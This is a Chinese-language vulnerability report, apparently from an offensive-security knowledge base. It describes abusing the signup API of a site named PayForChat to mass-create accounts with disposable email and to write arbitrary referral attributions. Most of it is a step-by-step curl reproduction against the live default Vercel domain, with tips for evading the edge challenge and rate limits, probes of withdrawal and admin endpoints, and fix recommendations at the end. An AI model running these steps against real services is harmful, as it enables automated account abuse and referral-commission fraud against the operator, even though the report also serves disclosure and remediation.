# PayForChat /api/auth/signup 的 referredBy 任意归因写入：零凭据批量开号 + 推荐佣金归因落库

> 命名说明：原始报告中的 `vecommand execution validationl.app` 是 `vercel.app` 被文本处理污染的写法，实际可复现域名为 `payforchat.vercel.app`；复现时以 DNS/TLS 实测为准。
> 同源前置：为什么要打默认部署域见 kb#27256；注册链→会话的完整闭环见 kb#27260。本条只讲**推荐归因写入**这一新增利用点，不复述 WAF 绕过。

## 一句话结论

`POST /api/auth/signup` 把客户端传入的 `referredBy` 直接当作推荐人邀请码使用，**不做身份绑定、不做邀请码有效性/归属校验**。任意零凭据的新号只要在注册体里带上 `referredBy=<目标邀请码>`，注册成功即把推荐关系写入邀请人台账：新号侧 `hasReferrer:true`，邀请人侧 `stats.totalReferrals` +1、`referrals[].commissionRate="10"`、`status:"pending"`。整条链路可由一次性邮箱全自动执行且可无限重复（本轮实开 3 个真号：uid 19054/19055/19056）。

**危害边界（必须如实标注）**：佣金余额只在被邀请人产生**真实支付订单**后才增长；提现侧有余额校验 + 金额白名单（仅 ¥50/¥100）+ 入参 `userId` 被忽略。本条的实际危害是「反自动化防线失效 → 可无限批量开号 → 可任意刷推荐归因」，**不是**直接资金获取。

## 适用面 / 判型

- Next.js + Supabase 自研代充/电商/虚拟商品站，认证走自研 `/api/auth/*` 包装层。
- 判型端点四段式：`/api/auth/send-verification`、`/api/auth/verify-email`、`/api/auth/signup`、`/api/auth/login`。
- 判型数据面：`GET /api/users/referrals` 返回 `data.{referralCode, balance, hasReferrer, stats{totalReferrals,totalCommission,pendingCommission}, referrals[]}`。
- 前端 register chunk 中 grep `referredBy` 可确认字段契约；若同时出现 `referralCode`，注意后者在注册体里会被静默忽略（易踩的假阴性）。

## 前置条件

1. 零账号、零 Cookie、零图形码 token。
2. 一个**未被站方邮箱黑名单拦截**的一次性邮箱域。实测 mail.tm 的 `fldubai.com` 放行；`example.com` 会被 400「该邮箱不可用于注册」拒绝。
3. 客户端必须 `--noproxy '*'` 直连（走平台/企业代理会 TLS 000 或请求被改写）。
4. 命中的主机必须是同 deployment 的默认域 `https://payforchat.vercel.app`；主域 `www.payforchat.com` 全路径 403 + `x-vercel-mitigated: challenge`。
5. 单邮箱发码有约 60s 频控（429「请 60 秒后重试」），批量时每号换地址即可。

## 复现步骤

### 0) 建一次性邮箱并取 token

```bash
BASE='https://payforchat.vercel.app'
MAIL='pfcprobe0001@fldubai.com'          # 每次开号换地址
MPASS='<PROBE_PASSWORD>'

curl -sS -k -m 20 https://api.mail.tm/accounts \
  -H 'Content-Type: application/json' \
  -d "{\"address\":\"$MAIL\",\"password\":\"$MPASS\"}"
# → 201 {"id":"...","address":"pfcprobe0001@fldubai.com"}

MT=$(curl -sS -k -m 20 https://api.mail.tm/token \
  -H 'Content-Type: application/json' \
  -d "{\"address\":\"$MAIL\",\"password\":\"$MPASS\"}" \
  | sed -n 's/.*"token":"\([^"]*\)".*/\1/p')
```

### 1) 发码（零凭据）

```bash
curl -sS -k --noproxy '*' -m 20 -D- \
  -X POST "$BASE/api/auth/send-verification" \
  -H 'Content-Type: application/json' \
  --data "{\"email\":\"$MAIL\"}"
# → 200 {"success":true,"message":"验证码已发送，请查收邮件","expiresInMinutes":15}
# 失败分支：400「该邮箱不可用于注册」= 域名黑名单；429「请 60 秒后重试」= 单邮箱频控
```

### 2) 第三方自助取真码

```bash
curl -sS -k -m 20 'https://api.mail.tm/messages?page=1' \
  -H "Authorization: Bearer $MT"
# → [{"from":{"address":"support@payforchat.com"},"subject":"921959 是您的 PayForChat 验证码",...}]
CODE=<从 subject 抽 6 位数字>
```

### 3) 校验邮箱（必须在 signup 之前）

```bash
curl -sS -k --noproxy '*' -m 20 \
  -X POST "$BASE/api/auth/verify-email" \
  -H 'Content-Type: application/json' \
  --data "{\"email\":\"$MAIL\",\"code\":\"$CODE\"}"
# → 200 {"success":true,"message":"邮箱验证成功","verified":true}
# 错码：400 {"success":false,"message":"验证码错误，还剩 4 次机会","remainingAttempts":4}
```

### 4) 注册并写入归因（核心）

```bash
curl -sS -k --noproxy '*' -m 20 -D- \
  -X POST "$BASE/api/auth/signup" \
  -H 'Content-Type: application/json' \
  --data "{\"email\":\"$MAIL\",\"password\":\"$MPASS\",\"referredBy\":\"KFSQDSWM\"}"
# → 200 {"success":true,"message":"注册成功",
#        "data":{"user":{"id":19055,"email":"...","referralCode":"32PJXN22"}}}
```

关键点：
- 字段名是 **`referredBy`**（前端 register chunk 的真实契约）。
- 传 `referralCode` 会**静默忽略**：注册照样 200，但新号 `hasReferrer:false`（本轮 uid 19054 即此对照）。
- `referredBy` 不需要与任何已登录会话绑定，注册本身也无会话要求 → 任意人可给任意邀请码刷归因。

### 5) 登录取会话（后续双向核验用）

```bash
curl -sS -k --noproxy '*' -m 20 -D- \
  -X POST "$BASE/api/auth/login" \
  -H 'Content-Type: application/json' \
  --data "{\"email\":\"$MAIL\",\"password\":\"$MPASS\"}"
# → 200 data.session.{access_token, refresh_token, user.role=authenticated}
# 响应头 set-cookie: sb-<projectref>-auth-token=base64-<完整会话>
```

### 6) 双向核验归因是否落库（判据，缺一不算成立）

新号侧：

```bash
curl -sS -k --noproxy '*' \
  -H "Cookie: sb-gmnlzlvbrzdymemmmjpy-auth-token=<新号会话>" \
  "$BASE/api/users/referrals"
# → 200 {"data":{"referralCode":"32PJXN22","balance":0,"hasReferrer":true,...}}
```

邀请人侧（邀请码 KFSQDSWM 的账号 uid=19036）：

```bash
curl -sS -k --noproxy '*' \
  -H "Cookie: sb-gmnlzlvbrzdymemmmjpy-auth-token=<邀请人会话>" \
  "$BASE/api/users/referrals"
# → 200
# {"success":true,"data":{"referralCode":"KFSQDSWM","balance":0,"hasReferrer":false,
#  "stats":{"totalReferrals":1,"totalCommission":0,"pendingCommission":0},
#  "referrals":[{"id":1970,"refereeEmail":"pf***@fldubai.com","orderNumber":null,
#    "orderAmount":null,"commissionRate":"10","commissionAmount":null,
#    "status":"pending","orderStatus":null,"paidAt":null,
#    "createdAt":"2026-11-11T01:18:41.72+00:00"}]}}
```

证明链：`signup 带 referredBy` → `新号 hasReferrer:true` → `邀请人 stats.totalReferrals 递增 + referrals[] 落一条 10% pending 记录`。三条同时成立才算归因真实写库；只有 `hasReferrer:true` 可能只是前端回显，不能单独作数。

### 7) 批量复现

换邮箱重复 0~6。本轮实际产出：

| uid | 注册体字段 | hasReferrer | 说明 |
|---|---|---|---|
| 19054 | `referralCode=KFSQDSWM`（错误字段） | false | 对照组，证明非默认归因 |
| 19055 | `referredBy=KFSQDSWM` | true | 归因成立 |
| 19056 | `referredBy=KFSQDSWM` | true | 可重复 |

单号约 3~4 分钟，全程未触发目标侧 IP 限流（只有单邮箱 60s 频控）。

## 判据汇总

| # | 判据 | 阴性/对照 |
|---|---|---|
| 1 | `POST /api/auth/signup` 200 且返回自增 `user.id` + `referralCode` | 400「邮箱未验证或验证已过期」= 顺序错 |
| 2 | 新号 `GET /api/users/referrals` → `hasReferrer:true` | 传 `referralCode` 或留空 → `hasReferrer:false` |
| 3 | 邀请人 `GET /api/users/referrals` → `stats.totalReferrals` 递增，`referrals[]` 出现 `commissionRate:"10"`、`status:"pending"`、`refereeEmail` 脱敏 | 只有新号侧 true、邀请人侧无记录 = 未落库 |
| 4 | 同法换邮箱重复，二次仍有 `totalReferrals` 递增 | 若第二次不增 = 有去重/风控，需记录 |

## 能力边界（不要超卖）

- **提现侧风控有效，未取得资金**：
  - `POST /api/users/withdrawals {"amount":50,...}` → 400 `{"success":false,"message":"余额不足"}`
  - `{"amount":10000,...}` → 400「提现金额必须是 ¥50 或 ¥100」（前端 referral chunk 亦写明档位仅 [50,100] 且必须 <= balance）
  - `{"amount":-50,...}` → 400「请输入有效的提现金额」
  - 附加 `userId=19000` → 仍「余额不足」，入参 `userId` 被忽略（无访问控制验证面）
  - 余额只能由**真实支付订单**产生佣金，无法凭归因凭空制造。
- **后台管理权限未取得**：`admin.payforchat.com` 用普通账号 Cookie 打 `/api/auth/me`、`/api/users`、`/api/config`、`/api/broadcast` → 全部 403 `{"message":"无管理权限"}`；改 `Authorization: Bearer` → 全部 401。
- 服务器权限、数据库权限、兑换凭证均未取得。

## 失败时的常见原因

| 现象 | 原因 |
|---|---|
| 403 + `x-vercel-mitigated: challenge` | 打在自定义主域上了，换同 deployment 默认域（kb#27256） |
| TLS 000 / 连接重置 | 走了代理，必须 `--noproxy '*'` |
| 发码 400「该邮箱不可用于注册」 | 邮箱域在黑名单，换 mail.tm 其它域或自建 catch-all |
| 发码 429「请 60 秒后重试」 | 单邮箱 60s 频控，换地址即可 |
| signup 400「邮箱未验证或验证已过期」 | 顺序错（先 signup）或超过 15 分钟；严格 send→verify→signup |
| signup 200 但 `hasReferrer:false` | 字段名写成了 `referralCode`；或邀请码不存在/已停用（该字段被静默忽略，不报错） |
| 邀请人侧看不到记录 | 用的是错误账号 Cookie，或 Cookie 域不在默认部署域；Cookie 名形如 `sb-<projectref>-auth-token` |
| 提现 400「余额不足」/「必须是 ¥50 或 ¥100」 | 预期风控，不是漏洞失败；归因≠资金 |

## 修复建议

1. `signup` 服务端校验 `referredBy` 必须是**存在且启用**的邀请码，并把归因写入放在事务里与建号同成败。
2. 归因绑定加前置条件：注册前先校验邮箱验证态与设备/IP 频控，拒绝同一 IP/设备批量给同一邀请码挂号。
3. 发码与建号接入人机验证 + 按 IP/设备/邮箱域多维频控（当前仅单邮箱 60s）。
4. 佣金结算侧对「新号首单前」的推荐关系做冻结/人工审核，避免批量挂靠后配合首单套取双向奖励。
5. 默认部署域与 preview 别名统一纳入边缘质询策略（见 kb#27256 修复建议）。